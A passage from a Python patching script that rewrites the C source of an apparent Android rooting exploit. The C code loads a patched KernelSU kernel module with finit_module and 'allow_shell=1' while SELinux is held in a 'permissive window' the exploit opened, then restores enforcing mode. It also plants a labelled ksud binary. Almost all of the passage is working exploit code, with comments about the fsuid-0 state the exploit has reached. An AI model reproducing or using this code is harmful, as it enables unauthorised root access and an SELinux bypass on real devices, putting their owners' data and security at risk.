static int ksu_load_module(void)
{
    struct stat st;
    int fd, werr = -1;

    if (file_size(KSU_KO_PATCHED) <= 0) {
        printf("[-] ksu: %s missing or not a regular file\\n", KSU_KO_PATCHED);
        return -1;
    }
    /* The parent patched the module while its fsuid still owned
     * /data/local/tmp; this process runs with fsuid 0 and cannot create
     * the temporary file there.  The permissive window is already open,
     * so the ksu_file label is not needed. */
    printf("[ksu] permissive: skipping ksu_file label\\n");
    ksu_sync();
    fd = open(KSU_KO_PATCHED, O_RDONLY | O_NOFOLLOW | O_CLOEXEC);
    if (fd < 0) {
        printf("[-] ksu: open %s failed errno=%d\\n", KSU_KO_PATCHED, errno);
        return -1;
    }
    if (fstat(fd, &st) != 0 || !S_ISREG(st.st_mode) || st.st_size <= 0) {
        printf("[-] ksu: %s failed regular-file check\\n", KSU_KO_PATCHED);
        close(fd);
        return -1;
    }
    printf("[ksu] module: loading %s size=%lld (regular/no-follow)\\n",
           KSU_KO_PATCHED, (long long)st.st_size);
    ksu_sync();
    errno = 0;
    {
        long rc = syscall(SYS_finit_module, fd, "allow_shell=1", 0);
        int fe = errno;
        int enf_err;

        close(fd);
        /* Close the window immediately, before any logging or
         * userspace work. */
        enf_err = restore_enforcing("finit_module");
        printf("[ksu] finit_module=%ld errno=%d enforce=%d\\n", rc, fe,
               read_int_file("/sys/fs/selinux/enforce"));
        ksu_sync();
        if (rc != 0 || enf_err != 0)
            return -1;
        werr = 0;
    }
    return werr;
}''', "ksu_load_module")
    kb = _hr(kb,
        'static int ensure_ksud(void)\n{\n    char apk[512] = "", lib[600];',
        'static int ensure_ksud(void)\n{\n    char apk[512] = "", lib[600];\n\n'
        '    printf("[ksu] ensure_ksud: begin\\n");', "ensure_ksud log")
    kb = _hr(kb,
'''        if (copy_file(KSU_KSDSRC, KSU_KSud, 0755) != 0) {
            printf("[-] ksu: cannot copy %s\\n", KSU_KSDSRC);
            return -1;
        }
        return set_ksu_label(KSU_KSud);''',
'''        if (copy_file(KSU_KSDSRC, KSU_KSud, 0755) != 0) {
            printf("[-] ksu: cannot copy %s\\n", KSU_KSDSRC);
            return -1;
        }
        if (set_ksu_label(KSU_KSud) != 0) {
            printf("[-] ksu: set_ksu_label %s failed\\n", KSU_KSud);
            return -1;
        }
        printf("[+] ksu: ensure_ksud refreshed from %s\\n", KSU_KSDSRC);
        return 0;''', "ensure_ksud log done")
    kb = _hr(kb,
'''    if (file_size(KSU_KSud) > 0) {
        if (set_ksu_label(KSU_KSud) != 0)
            return -1;
        return 0;
    }''',
'''    if (file_size(KSU_KSud) > 0) {
        if (set_ksu_label(KSU_KSud) != 0) {
            printf("[-] ksu: set_ksu_label existing %s failed\\n", KSU_KSud);
            return -1;
        }
        printf("[ksu] ensure_ksud: using existing %s\\n", KSU_KSud);
        return 0;
    }''', "ensure_ksud existing log")
    kb = _hr(kb,
'''    if (copy_file(lib, KSU_KSud, 0755) != 0) {
        printf("[-] ksu: cannot copy %s\\n", lib);
        return -1;
    }
    return set_ksu_label(KSU_KSud);''',
'''    if (copy_file(lib, KSU_KSud, 0755) != 0) {
        printf("[-] ksu: cannot copy %s\\n", lib);
        return -1;
    }
    if (set_ksu_label(KSU_KSud) != 0) {
        printf("[-] ksu: set_ksu_label %s failed\\n", KSU_KSud);
        return -1;
    }
    printf("[+] ksu: ensure_ksud extracted from %s\\n", lib);
    return 0;''', "ensure_ksud fallback log")
    open(kp, "w").write(kb)

    print("[+] patched source written to", DST)


if __name__ == "__main__":
    main()
